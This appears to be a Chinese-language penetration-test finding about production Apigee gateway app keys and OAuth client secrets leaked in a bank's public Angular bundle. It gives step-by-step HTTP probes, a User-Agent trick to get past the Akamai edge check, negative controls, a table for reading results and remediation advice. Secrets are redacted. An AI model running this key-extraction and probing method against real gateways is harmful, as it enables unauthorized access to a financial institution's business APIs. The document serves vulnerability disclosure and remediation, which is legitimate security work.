# cross.api Apigee 网关 app key：生产 bundle 泄漏 → per-key ACL 穿透至 DLECC 业务层

## 0. 来源与定性
- 2026-11-14 05:20–05:25 UTC，task#32 / finding_id=1556，verdict=verified / status=confirmed
- 执行位置：ARTEX 执行机，`curl -sk --noproxy '*'` 直连，UA = iPhone Safari 16
- 零账号、零 Cookie、零 TLS 客户端证书
- 定级 medium：生产网关应用密钥 + 内部/外部 clientSecret 明文泄漏 + 未授权业务面可达；
  但业务数据前缀仍需用户 JWT，未取得员工/客户数据

## 1. 凭据来源：生产 Angular bundle（不是 config.json）
入口：`https://<SPA_HOST>/main.<hash>.js`（本例 214180 字节，`main.e1840fb4e62177af.js`）

**边缘 UA 门（关键前置）**：Akamai 按 UA 判定，裸 curl UA 返回 `Access Denied`；
换浏览器/iPhone Safari UA 即 200。不要因为第一次 403 就判定资产不存在。

bundle 内模块常量结构（值入库时已脱敏为 `<REDACTED>`，复现时现拉现用）：

```js
production: true,
systemCode: "T8",
hubHost: "https://esbapi.<INTERNAL_CORP>",          // 内部 corp 主机，仅作拓扑情报
gatewayApigee: "https://cross.api.<BANK_DOMAIN>",

internal: {
  clientSecret: "<REDACTED>",
  appKeys: { apigee: "<REDACTED>", legacy: "<REDACTED>" }
},
external: {
  clientSecret: "<REDACTED>",
  appKeys: { apigee: "<REDACTED>", legacy: "" }
},
oauth2: {
  rhsso: {
    grantType: "password",
    scope: "openid",
    clientId: "<REDACTED>",            // 与 external.appKeys.apigee 同值
    clientSecret: "<REDACTED>",
    urls: {
      hostname: "https://cross.api.<BANK_DOMAIN>",
      accessToken: "/token",
      openid: "/auth/oauth/v1/authorize"
    }
  }
}
```

要点：
- external 与 internal 是两套 app key + clientSecret（internal 还多一个 legacy key）；
- `clientId` 与 `external.appKeys.apigee` 是同一个 UUID —— 说明这个 key 既是网关应用标识，
  也是 RHSSO 客户端标识；
- 同一批凭据常在同域 `/assets/config.json` 再下一份（字段语义更清楚）：
  参见 KB `spa-assets-config-json-rhsso-oauth-client-secret-unauth-leak`。两条互补：
  config.json 给「字段叫什么、token 端点是哪个」，bundle 给「appKeys / 内部 corp 拓扑」。
- 值会随构建轮换，复现必须从当前 bundle 重新提取，不要照抄本文。

## 2. 四步定标（必须带阴性对照）

### (a) 基线：不带 key
```http
GET /cryptographic_security/v1/keys HTTP/1.1
Host: cross.api.<BANK_DOMAIN>
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1
```
```
HTTP/2 401  (207 B)
{"timestamp":"...","httpStatus":"Unauthorized","errorCode":401,"trackingId":"..."}
```
→ 统一未授权壳，网关层拦截。

### (b) 带 key、同路径 GET：状态码改变 = key 被 per-key ACL 放行
```http
GET /cryptographic_security/v1/keys HTTP/1.1
Host: cross.api.<BANK_DOMAIN>
X-Application-Key: <external apigee appKey>
User-Agent: <iPhone Safari UA>
```
```
HTTP/2 405
{"errorCode":9009,"title":"Method not allowed",
 "message":"Method GET is not supported for this request.",
 "details":"Supported methods: POST","traceId":"..."}
```
→ 401 变 405：请求已越过网关 ACL 进入路由，只是方法不对。

### (c) 按 405 提示改 POST 空体：回显业务必填字段 = 到达业务校验层
```http
POST /cryptographic_security/v1/keys HTTP/1.1
Host: cross.api.<BANK_DOMAIN>
X-Application-Key: <external apigee appKey>
Content-Type: application/json

{}
```
```
HTTP/2 400
{"errorCode":9006,
 "title":"VALIDATION_ERROR_METHOD_ARGUMENT_NOT_VALID",
 "details":{"fields":["clientPublicKey","system"],
            "errors":{"clientPublicKey":"The clientPublicKey field is mandatory.",
                      "system":"The system field cannot be blank."}},
 "traceId":"..."}
```
→ 这是 DLECC 密钥交换服务的参数校验回显（不是网关壳）。`details.fields` 是免费的参数名 oracle。

### (d) 阴性对照（必做，防误报）
| 请求 | 结果 | 说明 |
|---|---|---|
| `GET /zzz/notexist/v1/foo`（带/不带 key） | 均 404 `{errorCode:404,internalErrorCode:404.001}` | 未注册路由的统一兜底，证明 (b)(c) 不是兜底回显 |
| `GET /cryptographic_security/v1/keys` 不带 key | 401 | 严格依赖 key |
| `GET /overtime/v1/overtime_requests`（带/不带 key） | 均 401（207B 同形壳） | 业务数据前缀仍需用户 JWT |
| `GET /employee-data-management/v1/`（带 key） | 404 | 该前缀对这把 key 未授权 |

## 3. 判据速查
| 现象 | 含义 |
|---|---|
| 无 key 401（~207B 统一壳）→ 有 key 405/400/422 | **命中**：key 通过 per-key ACL，已到业务层 |
| 403 `Application key is not allowed to call this resource method` | 另一类网关（如 esbapi）按资源矩阵拒；换该端点分权的 key |
| 全程 404（含随机路径） | 路径前缀错 / 未注册路由，别当越权 |
| 有 key 也 401 | 该资源要用户 JWT，key 只解决网关层 |
| Access Denied HTML | 边缘 UA 门（Akamai），换浏览器 UA |
| 假 200 / 代理页 | 没加 `--noproxy '*'` |

## 4. 影响与边界（本条实测到哪一步）
- 已证：external apigee app key 是 cross.api 网关有效凭据，per-key ACL 放行
  `cryptographic_security/v1/keys`（DLECC 密钥交换）资源，可匿名到达业务校验层。
- 未证 / 未取：员工与客户数据（`/overtime/*`、`/employee-data-management/*` 仍 401/404），
  access token（`/auth/oauth/v1/token` 上 `client_credentials` → 400 `OAuth endpoint did not
  understand your request`，`password` + 假账号 → 400 `{}`；`/auth/oauth/v1/authorize` → 307）。
- 故定 medium：凭据泄漏真实且可验证地穿透了网关，但尚未转化成数据面访问。
- 红线：密钥交换接口只做最小只读/校验探测，不要写入，也不要对内部 corp 主机扩散扫描。

## 5. 修复建议
- 网关 app key / OAuth clientSecret 不得打包进公网 bundle；
- Apigee per-key ACL 之外必须有用户级会话校验，不能「key 持有即可调用业务」；
- 内部 corp 主机名与 hub 地址不应出现在生产前端常量中；
- 轮换已泄漏的 apigee/legacy key 与两套 clientSecret。

## 6. 交叉引用
- 同主机同一批凭据的配置文件版：`spa-assets-config-json-rhsso-oauth-client-secret-unauth-leak`
- 同集团另一套网关（esbapi，走资源授权矩阵 + OTP/captcha/凭证管理业务）：
  `santander-esbapi-gw-app-key-frontend-leak-unauth-backend-api`